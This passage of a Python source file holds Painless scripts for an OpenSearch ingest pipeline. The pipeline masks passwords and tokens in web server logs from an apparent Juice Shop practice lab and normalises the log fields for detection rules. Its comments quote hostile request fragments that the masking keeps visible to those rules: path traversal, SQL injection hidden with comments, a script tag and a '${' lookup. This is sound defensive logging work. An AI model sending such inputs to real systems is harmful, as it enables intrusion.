// 수도 있어 값을 본다.
boolean seen(String name, String text, int at, Map names) {
  String last = name.toLowerCase().substring(name.lastIndexOf('.') + 1);
  return names.read.contains(last) && (last != 'original' || text.startsWith('/', at) || text.startsWith('\\/', at) || full(text, at));
}
// 규칙이 읽는 필드의 값이 요청 주소인지. 주소에서는 빈칸도 값에 든 글자일 수 있다(/a/1 token=../../etc). 주소로 보이지
// 않으면 같은 이름의 필드에 적은 SQL, 명령줄, user=kim password=… 로 보고, 빈칸 뒤에서 새 값이 시작한다고 본다.
boolean address(String name, String text, int at, int end, Map names) {
  String last = name.toLowerCase().substring(name.lastIndexOf('.') + 1);
  if (last == 'body_fields') { return true; } // 보내는 쪽이 늘 이름=값&… 꼴로 적는다.
  int i = at;
  if (last == 'request') {
    // GET /a HTTP/1.1. 메서드 뒤의 빈칸은 여럿일 수 있다.
    while (i < end && text.charAt(i) > (char)' ' && !among(text, i, '=/"\\:')) { i++; }
    if (!among(text, i, ' ')) { i = at; }
    while (among(text, i, ' ')) { i++; }
    return among(text, i, '/') || text.startsWith('\\/', i) || full(text, i);
  }
  boolean query = names.query.contains(last);
  boolean slash = among(text, at, '/') || text.startsWith('\\/', at) || full(text, at);
  if (slash && !query) { return true; }
  // 쿼리는 이름=값 이나 /a?… 로 시작하고, 경로는 a/1 로 시작한다. --url=… 는 명령줄, LoginRequest(email=… 와 [email=… 은
  // 객체를 찍은 것, /*db='shop'*/ 은 SQL 앞의 주석이다. 이런 글에도 뒤쪽에는 주소가 들어 있을 수 있어 첫 낱말만 본다.
  if (query && !among(text, at, '-[') && named(text, among(text, at, '?') ? at + 1 : at)) { return true; }
  boolean comment = text.startsWith('/*', at) || text.startsWith('\\/*', at);
  boolean link = false;
  for (; i < end && text.charAt(i) > (char)' '; i++) {
    if (text.charAt(i) == (char)'\\' && among(text, i + 1, 'nrt')) { return false; }
    if (!query) {
      if (among(text, i, '=/')) { return among(text, i, '/'); }
    } else {
      if (slash && !comment && among(text, i, '?')) { return true; }
      // ?--&q=x token=<script> 로 뒤의 공격을 숨기지 못하게, 매개변수가 이어지면 쿼리로 본다. 명령줄과 주석에 든 주소의 것은 아니다.
      link = link || among(text, i, '\'"') || text.startsWith('://', i) || text.startsWith(':\\/\\/', i);
      int next = among(text, i, '&') ? i + 1 : text.startsWith('\\u0026', i) ? i + 6 : 0;
      if (next > 0 && !link && named(text, next)) { return true; }
    }
  }
  return false;
}
// ; 뒤에 이름= 이 오면 거기서 다른 매개변수가 시작한다고 본다. ; 도 구분자로 읽는 서버가 있다.
boolean named(String text, int from) {
  int i = from;
  while (i < text.length() && i - from < 32 && (Character.isLetterOrDigit(text.charAt(i)) || among(text, i, '_-.[]'))) { i++; }
  return i > from && among(text, i, '=');
}
// 매개변수의 값이 끝나는 자리.
int valueEnd(String text, int from, boolean quoted) {
  int i = from;
  while (i < text.length()) {
    char c = text.charAt(i);
    if (c <= (char)' ' || c == (char)'&' || c == (char)'#' || (quoted && c == (char)'"')) { return i; }
    if (c == (char)';' && named(text, i + 1)) { return i; }
    if (quoted && c == (char)'\\') {
      if (text.startsWith('\\u0026', i)) { return i; }
      i++;
    }
    i++;
  }
  return text.length();
}
// 다른 값 안이나 경로에서 나온 이름의 값이 끝나는 자리.
int partEnd(String text, int from, boolean quoted) {
  int i = from;
  while (i < text.length() && text.charAt(i) > (char)' ' && !among(text, i, '&#;,)}]"?/') && !(quoted && among(text, i, '\\'))) { i++; }
  return i;
}
// 따옴표로 싼 글이 끝나는 자리, 곧 닫는 따옴표. 닫지 않았으면 글의 끝이다.
int quoteEnd(String text, int from) {
  int i = from;
  while (i < text.length() && text.charAt(i) != (char)'"') { i += text.charAt(i) == (char)'\\' ? 2 : 1; }
  return (int)Math.min(i, text.length());
}
// address: 규칙이 읽는 주소다. 빈칸도 값에 든 글자일 수 있어 거기서 새로 시작하지 않는다(/a/1 token=../../etc).
String maskPairs(String text, boolean quoted, boolean free, boolean address, Map names) {
  StringBuilder out = new StringBuilder();
  // spare: 가리지 못한 값을 읽는 데 더 쓸 수 있는 글자 수. token=token=… 을 늘어놓은 줄이 이름마다 끝까지 다시 읽게 하지 못한다.
  int copied = 0, from = 0, spare = 4096 + 4 * text.length();
  // slash: 이 낱말에 / 가 있었다. query: 쿼리 안이다. open: 마지막 구분자 뒤에 = 가 있었다(값 안이다).
  boolean slash = false, query = false, open = false;
  for (int i = 0; i < text.length(); i++) {
    char c = text.charAt(i);
    int width = 1;
    if (quoted && c == (char)'\\') {
      // JSON 에서는 & 를 \u0026, = 를 \u003d, / 를 \/ 로 적기도 한다. 그 밖의 \ 는 뒤 글자와 함께 건너뛴다.
      if (text.startsWith('\\u0026', i)) { c = (char)'&'; width = 6; }
      else if (text.startsWith('\\u003d', i) || text.startsWith('\\u003D', i)) { c = (char)'='; width = 6; }
      else if (text.startsWith('\\/', i)) { c = (char)'/'; width = 2; }
      else {
        if (among(text, i + 1, '"')) { from = i + 2; }
        i++;
        continue;
      }
    }
    int next = i + width;
    if (c <= (char)' ' && address) { open = true; from = next; }
    else if (c <= (char)' ' || (quoted && c == (char)'"')) { slash = false; query = false; open = false; from = next; }
    else if (c == (char)'&') { open = false; from = next; }
    else if (c == (char)'?') { open = open && query; query = true; from = next; }
    else if (c == (char)'/' || c == (char)';') { open = open && query; slash = slash || c == (char)'/'; from = next; }
    else if (c == (char)',' || c == (char)'"' || c == (char)'{' || c == (char)'(' || c == (char)'#') { from = next; }
    else if (c == (char)'=') {
      int found = kind(text.substring((int)Math.max(from, i - 128), i), names);
      boolean whole = !open && (query || !slash);
      query = query || whole;
      open = true;
      from = next;
      if (found != 0 && (whole || spare > 0)) {
        // auth="Bearer …" 는 닫는 따옴표까지가 값이다. 따옴표 뒤에 값이 오지 않으면 앞에서 연 글을 닫은 것이다
        // ("https://…/?token=" "curl/8"). 규칙이 읽는 주소에서는 따옴표도 값에 든 글자라 나눠 보지 않는다.
        boolean wrapped = (quoted || free) && among(text, next, '"') && next + 1 < text.length()
          && text.charAt(next + 1) > (char)' ' && !among(text, next + 1, '",;:)]}');
        int start = wrapped ? next + 1 : next, end = 0;
        if (wrapped) { end = quoteEnd(text, start); }
        else { end = whole || free ? valueEnd(text, start, quoted) : partEnd(text, start, quoted); }
        int read = end - start;
        String value = text.substring(start, end);
        // 번호나 토큰에는 따옴표가 들지 않는다. 글자열 안의 JSON 에서는 거기서 값이 끝난다.
        if (!wrapped && (found < 3 || !whole) && value.indexOf('"') >= 0) {
          end = start + value.indexOf('"');
          while (end > start && text.charAt(end - 1) == (char)'\\') { end--; }
          value = text.substring(start, end);
        }
        if (quoted) { value = value.replace('\\/', '/').replace('\\u003d', '='); }
        // 값이 SQL 주석 앞에서 끊겼으면(1e0union/**/select) 가리지 않는다. 앞부분을 가리면 뒤에 남은 것으로는 규칙이 알아보지 못한다.
        boolean cut = text.startsWith('/*', end) || text.startsWith('\\/*', end);
        if (end > start && !cut && hide(found, value, whole || free || wrapped, free || wrapped, names)) {
          out.append(text.substring(copied, start)).append('***');
          copied = end;
          next = end;
        } else { spare -= read; }
      }
    }
    i = next - 1;
  }
  return copied == 0 ? text : out.append(text.substring(copied)).toString();
}
// quote 자리의 따옴표로 시작하는 JSON 값(또는 배열의 첫 값)의 이름. 없으면 빈 글자열.
String keyOf(String text, int quote) {
  int end = quote - 1;
  while (end > 0 && (text.charAt(end) <= (char)' ' || text.charAt(end) == (char)'[')) { end--; }
  if (end < 1 || text.charAt(end) != (char)':') { return ''; }
  end--;
  while (end > 0 && text.charAt(end) <= (char)' ') { end--; }
  int from = end < 1 || text.charAt(end) != (char)'"' ? -1 : text.lastIndexOf('"', end - 1);
  return from < 0 ? '' : text.substring(from + 1, end);
}
String maskLogin(String text, String mark, boolean line, boolean free, Map names) {
  StringBuilder out = new StringBuilder();
  int copied = 0;
  for (int at = text.indexOf(mark); at >= 0; at = text.indexOf(mark, at + mark.length())) {
    int start = at + mark.length(), end = start, scheme = at;
    while (end < text.length() && text.charAt(end) > (char)' ' && !among(text, end, '/?#"')) { end++; }
    String host = text.substring(start, end);
    int sign = host.lastIndexOf('@'), colon = host.indexOf(':');
    if (colon < 0 || colon > sign) { continue; }
    while (scheme > 0 && Character.isLetterOrDigit(text.charAt(scheme - 1))) { scheme--; }
    String key = line && among(text, scheme - 1, '"') ? keyOf(text, scheme - 1) : '';
    boolean sure = free || (key != '' && !seen(key, text, scheme, names));
    if (!hide(3, host.substring(colon + 1, sign), sure, free, names)) { continue; }
    out.append(text.substring(copied, start + colon + 1)).append('***');
    copied = start + sign;
  }
  return copied == 0 ? text : out.append(text.substring(copied)).toString();
}
// 매개변수에 인코딩해 넣은 JSON: %22userPw%22%3A%22…%22
String maskEncoded(String text, boolean free, Map names) {
  StringBuilder out = new StringBuilder();
  int copied = 0, open = text.indexOf('%22');
  while (open >= 0) {
    int close = text.indexOf('%22', open + 3);
    if (close < 0) { break; }
    int from = close + 3, start = open + 3;
    open = close;
    // 사이에 이름에 쓰지 않는 글자가 있으면 이름이 아니라 다른 글이다.
    int letter = start;
    while (letter < close && (Character.isLetterOrDigit(text.charAt(letter)) || among(text, letter, '_-.[]'))) { letter++; }
    if (letter < close) { continue; }
    if (text.startsWith('%3A', from) || text.startsWith('%3a', from)) { from += 3; }
    else if (among(text, from, ':')) { from++; }
    else { continue; }
    while (among(text, from, '+') || (among(text, from, '%') && from + 3 <= text.length()
           && ['%20', '%09', '%0a', '%0d'].contains(text.substring(from, from + 3).toLowerCase()))) { from += among(text, from, '+') ? 1 : 3; }
    int found = kind(text.substring((int)Math.max(start, close - 128), close), names);
    if (found == 0) { continue; }
    boolean inside = text.startsWith('%22', from);
    if (inside) { from += 3; }
    int end = inside ? text.indexOf('%22', from) : from;
    if (!inside) { while (end < text.length() && Character.isLetterOrDigit(text.charAt(end))) { end++; } }
    if (end <= from || ['null', 'true', 'false'].contains(text.substring(from, end))) { continue; }
    if (!hide(found, text.substring(from, end), free, free, names)) { continue; }
    out.append(text.substring(copied, from)).append('***');
    copied = end;
    open = text.indexOf('%22', inside ? end + 3 : end);
  }
  return copied == 0 ? text : out.append(text.substring(copied)).toString();
}
// 공백을 건너뛴다. 글자열 안의 JSON 에서는 줄바꿈과 탭을 \n \t 로, 그 안의 JSON 에서는 \\n \\t 로 적는다. nginx 는 \x0A \x09 로 적는다.
int skip(String text, int from, int slashes) {
  String mark = slashes > 1 ? '\\\\' : '\\';
  int i = from;
  while (i < text.length()) {
    if (text.charAt(i) <= (char)' ') { i++; }
    else if (slashes > 0 && text.startsWith(mark, i) && among(text, i + mark.length(), 'tnr')) { i += mark.length() + 1; }
    else if (slashes > 0 && text.startsWith(mark + 'x0', i) && among(text, i + mark.length() + 2, '9AD')) { i += mark.length() + 3; }
    else { break; }
  }
  return i;
}
// JSON 값이 끝나는 자리. slashes 는 이 층의 따옴표 앞에 붙는 \ 의 수다(글자열 안의 JSON 은 1, 그 안의 JSON 은 3, 또 그 안은 7).
int jsonEnd(String text, int from, int slashes) {
  boolean inside = false;
  int depth = 0, before = 0;
  for (int i = from; i < text.length(); i++) {
    char c = text.charAt(i);
    if (c == (char)'\\') { before++; continue; }
    int run = before;
    before = 0;
    if (c == (char)'"') {
      // 바깥 층의 따옴표가 오면 이 층의 글이 거기서 끝난다.
      if (slashes > 0 && run % 2 == 0) { return i; }
      if (slashes > 1 && run % 4 == 1) { return i - 1; }
      if (slashes > 3 && run % 8 == 3) { return i - 3; }
      if (!inside) { inside = true; }
      else if (run % (2 * (slashes + 1)) == slashes) {
        inside = false;
        if (depth == 0) { return i + 1; }
      }
    } else if (!inside) {
      if (depth == 0 && (run > 0 || c == (char)',' || c <= (char)' ')) { return i - run; }
      if (c == (char)'[' || c == (char)'{') { depth++; }
      else if (c == (char)']' || c == (char)'}') {
        depth--;
        if (depth <= 0) { return depth < 0 ? i : i + 1; }
      }
    }
  }
  return text.length();
}
// line: 로그 한 줄이다. 맨 바깥의 이름은 웹 서버가 적었고, 글자열 안의 이름은 규칙이 읽는 필드의 것이면 요청한 쪽이 적었다고 본다.
// free: 규칙이 읽지 않는 필드다.
String maskKeys(String text, boolean line, boolean free, Map names) {
  StringBuilder out = new StringBuilder();
  int copied = 0, slashes = 0, spare = 4096 + 4 * text.length();
  int[] opened = new int[] { 0, -1, -1, -1 };
  String[] keys = new String[4];
  for (int i = 0; i < text.length() && spare > 0; i++) {
    char c = text.charAt(i);
    if (c == (char)'\\') { slashes++; continue; }
    int before = slashes;
    slashes = 0;
    if (c != (char)'"' || before % 16 == 15) { continue; }
    // 따옴표의 층. 앞에 붙은 \ 가 짝수면 맨 바깥(0), 넷으로 나눠 하나 남으면 글자열 안의 JSON(1), 여덟으로 나눠 셋 남으면 그 안의
    // JSON(2), 일곱 남으면 또 그 안의 JSON(3)이다. Docker 가 감싼 줄의 본문은 한 층 더 깊다.
    // 바깥 따옴표가 오면 안쪽 이름은 새로 시작한다.
    int level = before % 2 == 0 ? 0 : before % 4 == 1 ? 1 : before % 8 == 3 ? 2 : 3, own = (1 << level) - 1;
    int from = opened[level];
    opened[level] = i + 1;
    for (int inner = level + 1; inner < 4; inner++) { opened[inner] = -1; keys[inner] = null; }
    int colon = skip(text, i + 1, own);
    if (from < 0 || !among(text, colon, ':')) { continue; }
    String key = text.substring((int)Math.max(from, i - own - 128), i - own);
    keys[level] = key;
    int found = kind(key, names);
    if (found == 0) { continue; }
    boolean sure = free || line;
    for (int outer = 0; outer < level && !free; outer++) {
      // 글자열 안이 JSON 이 아니라 로그 한 줄이면(Docker 가 감싼 nginx 줄) 그 층에는 이름이 없다. 바깥 이름만 본다.
      if (outer == 1 && (opened[1] < 0 || keys[1] == null)) { continue; }
      sure = sure && keys[outer] != null && !seen(keys[outer], text, opened[outer], names);
    }
    int start = skip(text, colon + 1, own), end = jsonEnd(text, start, own);
    String quote = text.substring(i - own, i + 1), value = text.substring(start, end);
    if (['', 'null', 'true', 'false', quote + quote].contains(value)) { continue; }
    if (value.length() > 2 * quote.length() && value.startsWith(quote) && value.endsWith(quote)) {
      value = value.substring(quote.length(), value.length() - quote.length());
    }
    if (!hide(found, value, sure, sure, names)) { spare -= end - start; continue; }
    out.append(text.substring(copied, start)).append(quote).append('***').append(quote);
    copied = end;
    i = end - 1;
  }
  return copied == 0 ? text : out.append(text.substring(copied)).toString();
}
String maskValues(String text, boolean quoted, boolean line, boolean free, boolean address, Map names) {
  text = maskPairs(maskEncoded(text, free, names), quoted, free, address, names);
  return maskLogin(maskLogin(text, '://', line, free, names), ':\\/\\/', line, free, names);
}
// access: 접속 로그 한 줄에서 요청까지다. 이름 없는 글자열이 요청이다. 한 줄이 아니면 이 글이 요청 주소다.
String maskPart(String text, boolean line, boolean free, boolean access, Map names) {
  boolean quoted = line || (free && among(text, 0, '{['));
  if (text.indexOf('"') >= 0) { text = maskKeys(text, line, free, names); }
  if (!line || free) { return maskValues(text, quoted, line, free, access, names); }
  // JSON 한 줄에서는 글자열마다 그 이름을 본다. 규칙이 읽지 않는 필드(참조 주소, 본문)의 값이면 안의 이름이 어디서 나왔든 모두 가린다.
  StringBuilder out = new StringBuilder();
  int copied = 0;
  for (int i = text.indexOf('"'); i >= 0; i = text.indexOf('"', i + 1)) {
    int end = quoteEnd(text, i + 1), stop = end;
    String key = keyOf(text, i);
    boolean read = key == '' ? access : seen(key, text, i + 1, names);
    if (read && key == '') {
      // 버전 뒤에 온 것은 주소가 아니다. 이름이 있는 필드에서는 값에 적어 넣은 글자일 수 있다.
      int version = text.lastIndexOf(' HTTP/', end);
      if (version > i) { stop = version; }
    }
    if (read || key != '') {
      out.append(maskValues(text.substring(copied, i + 1), quoted, line, false, false, names))
        .append(maskValues(text.substring(i + 1, stop), quoted, line, !read, read && (key == '' || address(key, text, i + 1, end, names)), names));
      copied = stop;
    }
    i = end;
  }
  return out.append(maskValues(text.substring(copied), quoted, line, false, false, names)).toString();
}
// 접속 로그 한 줄에서 "GET /a HTTP/1.1" 이 끝나는 자리. 그런 줄이 아니면 0. 요청 앞의 사용자 이름에 든 따옴표는 \" 로 적힌다.
int requestEnd(String text) {
  int open = quoteEnd(text, 0), close = open >= text.length() ? open : quoteEnd(text, open + 1);
  return close < text.length() && text.substring(open, close).contains(' HTTP/') ? close + 1 : 0;
}
// from 을 to 로 바꾼다. \\ 한 쌍은 글자 \ 하나라 건너뛴다. 그러지 않으면 \\\u0022(글자 \ 와 따옴표)를 잘못 끊어 읽는다.
String swap(String text, String from, String to) {
  StringBuilder out = new StringBuilder();
  int copied = 0;
  for (int at = text.indexOf('\\'); at >= 0; at = text.indexOf('\\', at)) {
    if (!text.startsWith(from, at)) { at += 2; continue; }
    out.append(text.substring(copied, at)).append(to);
    at += from.length();
    copied = at;
  }
  return copied == 0 ? text : out.append(text.substring(copied)).toString();
}
String maskText(String text, boolean line, boolean free, boolean address, Map names) {
  // nginx 는 따옴표와 \ 를 \x22 와 \x5C 로, .NET 은 따옴표를 \u0022 로 적는다. \" 와 \\ 로 바꿔 놓고 가린 뒤 되돌린다.
  boolean plainQuotes = text.indexOf('\\"') < 0;
  boolean hex = plainQuotes && text.indexOf('\\x22') >= 0 && text.indexOf('\\\\') < 0;
  boolean wide = plainQuotes && !hex && text.indexOf('\\u0022') >= 0;
  // JSON 으로 감싼 nginx 줄(Docker 의 로그 파일, JSON 로그의 본문 필드)에는 \\x22 와 \\x5C 로 남는다.
  boolean packed = !hex && !wide && text.indexOf('\\\\x22') >= 0 && text.indexOf('\\\\\\') < 0;
  // 따옴표부터 바꾼다. 요청에 글자로 적힌 \x22 는 \x5Cx22 로 남는데, \ 를 먼저 되돌리면 그것도 따옴표로 읽는다.
  if (hex) { text = text.replace('\\x22', '\\"').replace('\\x5C', '\\\\'); }
  if (wide) { text = swap(text, '\\u0022', '\\"'); }
  if (packed) { text = text.replace('\\\\x22', '\\\\\\"').replace('\\\\x5C', '\\\\\\\\'); }
  // 글자열 안의 JSON 도 .NET 이 만들었으면 안쪽 따옴표가 \\u0022 로 남는다.
  boolean inner = wide && text.indexOf('\\\\\\"') < 0;
  if (inner) { text = text.replace('\\\\u0022', '\\\\\\"'); }
  // 한 줄 로그에서 요청 뒤에 온 참조 주소나 본문은 규칙이 읽지 않는다(User-Agent 는 읽지만 ${ 는 언제나 남긴다).
  int request = line ? requestEnd(text) : 0;
  text = maskPart(text.substring(0, request), line, false, true, names) + maskPart(text.substring(request), line, free || request > 0, address, names);
  if (hex) { text = text.replace('\\\\', '\\x5C').replace('\\"', '\\x22'); }
  if (packed) { text = text.replace('\\\\\\\\', '\\\\x5C').replace('\\\\\\"', '\\\\x22'); }
  if (inner) { text = text.replace('\\\\\\"', '\\\\u0022'); }
  if (wide) { text = swap(text, '\\"', '\\u0022'); }
  return text;
}
// 이름이 비밀값이면 값을 통째로 가리고, 아니면 안을 본다.
def mask(def value, String name, Map names, int depth) {
  int found = value == null ? 0 : kind(name, names);
  boolean nested = value instanceof Map || value instanceof List;
  if (found == 3 || (found != 0 && !nested && hide(found, value.toString(), true, true, names))) { return '***'; }
  if (value instanceof String) {
    boolean read = seen(name, value, 0, names);
    return maskText(value, false, !read, read && address(name, value, 0, value.length(), names), names);
  }
  if (!nested) { return value; }
  if (depth > 20) { return '***'; }
  if (value instanceof Map) {
    for (key in new ArrayList(value.keySet())) { value.put(key, mask(value.get(key), key.toString(), names, depth + 1)); }
  } else {
    for (int i = 0; i < value.size(); i++) { value.set(i, mask(value.get(i), name, names, depth + 1)); }
  }
  return value;
}
for (key in new ArrayList(ctx.keySet())) {
  if (key.startsWith('_') || params.keep.contains(key)) { continue; }
  def value = ctx.get(key);
  if (key == 'message' && value instanceof String) { ctx.message = maskText(value, true, false, false, params.names); }
  else if (value != null) { ctx.put(key, mask(value, key, params.names, 0)); }
}
"""
# 가리다가 실패하면 원문을 남기지 않는다. 어느 파일의 어느 줄인지만 남긴다.
WEB_MASK_DROP = """
for (key in new ArrayList(ctx.keySet())) {
  if (!key.startsWith('_') && !params.keep.contains(key)) { ctx.remove(key); }
}
ctx.message = params.note;
"""
# 이름만 보면 비밀값이지만 보내는 쪽이 규칙의 이름으로 일부러 넣은 필드와, 수집기가 붙인 필드.
WEB_MASK_KEEP = ["@timestamp", "session", "artex_verification_id", "log_file", "log_offset"]
# 규칙이 읽는 필드만 맨 위에 두고, 나머지는 색인하지 않는 original 에 담는다. 로그마다 같은 이름을 다른
# 형식으로 쓰므로(user 가 글자이거나 묶음이거나) 그대로 색인하면 먼저 온 형식과 다른 로그가 거절된다.
WEB_SCRIPT = """
def at(Map doc, String name) {
  if (doc.containsKey(name)) { return doc.get(name); }
  for (int dot = name.indexOf('.'); dot > 0; dot = name.indexOf('.', dot + 1)) {
    def inner = doc.get(name.substring(0, dot));
    if (inner instanceof Map) {
      def found = at(inner, name.substring(dot + 1));
      if (found != null) { return found; }
    }
  }
  return null;
}
String pick(List docs, List names) {
  for (doc in docs) {
    for (name in names) {
      def value = at(doc, name);
      if (value instanceof List) { value = value.isEmpty() ? null : value.get(0); }
      if (value == null || value instanceof Map) { continue; }
      String text = value.toString().trim();
      if (text.length() > 0 && text != '-') { return text; }
    }
  }
  return null;
}
def number(String text) {
  if (text == null) { return null; }
  try { return Long.parseLong(text); } catch (NumberFormatException e) { return null; }
}
// 203.0.113.5:52341 과 [2001:db8::1]:443 에서 주소만 남긴다.
String bare(String text) {
  int colon = text.indexOf(':');
  if (text.startsWith('[') && text.indexOf(']') > 0) { return text.substring(1, text.indexOf(']')); }
  return colon > 0 && colon == text.lastIndexOf(':') ? text.substring(0, colon) : text;
}
boolean address(String text) {
  int colon = text.indexOf(':');
  boolean six = colon >= 0 && colon < text.lastIndexOf(':');
  if (!six && (colon >= 0 || text.indexOf('.') < 0)) { return false; }
  for (int i = 0; i < text.length(); i++) {
    if ((six ? '0123456789abcdefABCDEF:.' : '0123456789.').indexOf(text.substring(i, i + 1)) < 0) { return false; }
  }
  return true;
}
void put(Map out, String name, String text, int limit) {
  if (text == null || text.length() == 0) { return; }
  if (text.length() > limit) {
    out[name] = text.substring(0, limit);
    out[name + '_truncated'] = true;
  } else {
    out[name] = text;
  }
}

List docs = ctx.web_line instanceof Map ? [ctx.web_line, ctx] : [ctx];
Map names = params.names;
Map out = [:];

String method = pick(docs, names.method);
String uri = null;
String request = pick(docs, names.request);
if (request != null && request.indexOf(' ') > 0) {
  int start = request.indexOf(' '), end = request.lastIndexOf(' HTTP/');
  method = request.substring(0, start);
  uri = end > start ? request.substring(start + 1, end) : request.substring(start + 1);
}
if (uri == null) { uri = pick(docs, names.uri); }
String query = null;
if (uri == null) {
  uri = pick(docs, names.path);
  query = pick(docs, names.query);
}
if (uri != null) {
  // 이름이 대문자(HTTP://)이거나 다른 것(ftp://)이어도 받는 서버가 있다.
  int scheme = uri.indexOf('://');
  for (int i = 0; i < scheme; i++) {
    if (!Character.isLetterOrDigit(uri.charAt(i)) && '+-.'.indexOf(uri.substring(i, i + 1)) < 0) { scheme = -1; }
  }
  if (scheme > 0) {
    // http://shop.example?id=1 처럼 경로 없이 쿼리가 올 수도 있다.
    int host = scheme + 3, slash = uri.indexOf('/', host), mark = uri.indexOf('?', host);
    uri = mark >= 0 && (slash < 0 || mark < slash) ? '/' + uri.substring(mark) : slash < 0 ? '/' : uri.substring(slash);
  }
  if (query != null && query.startsWith('?')) { query = query.substring(1); }
  int mark = uri.indexOf('?');
  if (mark >= 0) {
    String own = uri.substring(mark + 1);
    uri = uri.substring(0, mark);
    // 쿼리를 따로도 적은 로그에서는 둘 다 남긴다. 어느 쪽이 들어온 것인지 알 수 없다.
    if (query == null || query == own) { query = own; }
    else if (own.length() > 0) { query = query + '&' + own; }
  }
} else if (query != null && query.startsWith('?')) { query = query.substring(1); }
put(out, 'method', method, 64);
put(out, 'path', uri, params.limit);
put(out, 'query', query, params.limit);
put(out, 'user_agent', pick(docs, names.user_agent), params.limit);
put(out, 'user', pick(docs, names.user), 256);
put(out, 'target', pick(docs, names.target), 256);

def status = number(pick(docs, names.status));
if (status != null && status >= 100 && status <= 999) { out.status = status; }
def bytes = number(pick(docs, names.response_bytes));
if (bytes != null) { out.response_bytes = bytes; }
String source = pick(docs, names.source_ip);
if (source != null && source.indexOf(',') > 0) { source = source.substring(0, source.indexOf(',')).trim(); }
source = source == null ? pick(docs, names.host) : bare(source);
if (source != null && address(source)) { out.source_ip = source; }

String time = pick(docs, names.time);
if (time != null) {
  try {
    BigDecimal seconds = new BigDecimal(time);
    // 밀리초, 마이크로초, 나노초로 적은 것을 초로 바꾼다. 그래도 2000년부터 2100년 사이가 아니면 날짜를 이어 쓴 숫자
    // (20261228100001, 202612281000, 20261228)다.
    while (seconds.compareTo(new BigDecimal('100000000000')) > 0) { seconds = seconds.movePointLeft(3); }
    time = seconds.compareTo(new BigDecimal('4102444800')) > 0 || seconds.compareTo(new BigDecimal('946684800')) < 0
      ? null : seconds.toPlainString();
  } catch (NumberFormatException e) { }
}
def received = ctx.get('@timestamp');

boolean web = out.path != null || out.status != null;
Map rest = [:];
for (key in new ArrayList(ctx.keySet())) {
  if (key.startsWith('_') || params.keep.contains(key)) { continue; }
  def value = ctx.remove(key);
  if (key != 'web_line' && key != '@timestamp') { rest[key] = value; }
}
if (!rest.isEmpty()) { ctx.original = rest; }
ctx.putAll(out);
ctx.event = ['dataset': web ? params.dataset : params.unparsed];
ctx.event_kind = web ? 'audit' : 'other';
if (received != null) { ctx['@timestamp'] = received; }
if (time != null) { ctx.web_time = time; }
"""


def web_mappings():
    """웹 로그 인덱스 매핑. 감사 로그와 같은 필드에, 규칙이 읽지 않는 나머지를 색인하지 않고 담는 original 을 더한다."""
    mappings = index_mappings()
    mappings["properties"].update({
        # 주소가 아닌 값 하나로 색인이 거절하면 수집기가 그 줄을 끝없이 다시 보낸다.
        "source_ip": {"type": "ip", "ignore_malformed": True},
        "original": {"type": "object", "enabled": False}, "log_file": KEYWORD, "log_offset": {"type": "long"},
        "path_truncated": {"type": "boolean"}, "query_truncated": {"type": "boolean"}})
    return mappings


def web_processors():
    """웹 서버 로그 한 건을 감사 프록시 로그와 같은 필드로 맞추는 수집 파이프라인 처리기."""
    lined = "ctx.web_line?.request != null"
    return [
        # 수집기에 따라 한 줄이 log(Fluent Bit)에 있거나 message(Filebeat, Vector)에 있다.
        {"rename": {"if": "ctx.log instanceof String && ctx.message == null", "field": "log", "target_field": "message"}},
        {"script": {"lang": "painless", "source": WEB_MASK_SCRIPT, "params": {"names": WEB_SECRETS, "keep": WEB_MASK_KEEP},
                    "on_failure": [{"script": {"lang": "painless", "source": WEB_MASK_DROP,
                                               "params": {"keep": ["log_file", "log_offset"], "note": WEB_MASK_FAILED}}}]}},
        {"json": {"if": "ctx.message instanceof String && ctx.message.startsWith('{')", "field": "message",
                  "target_field": "web_line", "ignore_failure": True}},
        {"grok": {"if": "ctx.message instanceof String && !ctx.message.startsWith('{')", "field": "message",
                  "patterns": [WEB_LINE], "pattern_definitions": {"WEBQUOTED": r'(?:[^"\\]|\\.)*', "WEBUSER": r".+?"},
                  "ignore_failure": True}},
        # 한 줄 로그에서는 웹 서버가 따옴표 등을 \x22 나 \" 로 바꿔 적는다. 규칙이 읽을 수 있게 되돌린다.
        {"gsub": {"if": lined, "field": "web_line.request", "pattern": r"\\x([0-9A-Fa-f]{2})", "replacement": "%$1", "ignore_failure": True}},
        {"gsub": {"if": lined, "field": "web_line.request", "pattern": r'\\(["\\])', "replacement": "$1", "ignore_failure": True}},
        {"script": {"lang": "painless", "source": WEB_SCRIPT, "params": {
            "names": WEB_NAMES, "keep": WEB_KEEP, "limit": KEYWORD["ignore_above"], "dataset": WEB_DATASET, "unparsed": WEB_UNPARSED}}},
        {"set": {"field": "@timestamp", "value": "{{{_ingest.timestamp}}}", "override": False}},
        {"date": {"if": "ctx.web_time != null", "field": "web_time", "target_field": "@timestamp",
                  "formats": ["ISO8601", "dd/MMM/yyyy:HH:mm:ss Z", "UNIX"], "ignore_failure": True}},
        {"remove": {"field": "web_time", "ignore_missing": True}},
        # 같은 파일의 같은 줄을 다시 받으면 같은 문서가 되게 한다(로그 수집기가 파일과 위치를 붙여 보낸다).
        {"fingerprint": {"if": "ctx.log_file != null && ctx.log_offset != null", "fields": ["log_file", "log_offset", "message"],
                         "target_field": "id", "hash_method": "SHA-256@2.16.0"}},
        # 앞에 붙는 해시 이름과 주소에 쓸 수 없는 글자를 뺀다.
        {"gsub": {"field": "id", "pattern": "^[^:]+:|[/+=]", "replacement": "", "ignore_missing": True}},
        {"set": {"if": "ctx.id != null", "field": "_id", "value": "{{{id}}}"}},
    ] + [step for source in NORMALIZED for step in normalize_processors(source)]


def templates(node):
    # The audit proxy writes no target or dataset; the pipeline adds them without
    # overwriting values a document already carries (the sample index sets its own).
    node.call("PUT", f"/_ingest/pipeline/{PIPELINE}", {
        "description": "실습 감사 프록시 로그를 ARTEX OpenSearch 연결 기본 필드에 맞춘다",
        "processors": [
            {"date": {"if": "ctx.timestamp != null", "field": "timestamp", "formats": ["ISO8601"], "target_field": "@timestamp"}},
            {"set": {"field": "target", "value": TARGET, "override": False}},
            {"set": {"if": "ctx.event_kind != null", "field": "event.dataset", "value": "juice_shop.{{{event_kind}}}", "override": False}},
        ] + [step for source in NORMALIZED for step in normalize_processors(source)],
    })
    body = {
        "settings": {"number_of_shards": 1, "number_of_replicas": 0, "default_pipeline": PIPELINE},
        "mappings": index_mappings(),
    }
    node.call("DELETE", f"/_index_template/{OLD_TEMPLATE}", ok=(200, 404))
    node.call("PUT", f"/_index_template/{SAMPLE_TEMPLATE}", {
        "index_patterns": ["practice-sample-*"], "priority": 200, "template": body})
    # No alias in the template: a rollover refuses an alias that a template also adds,
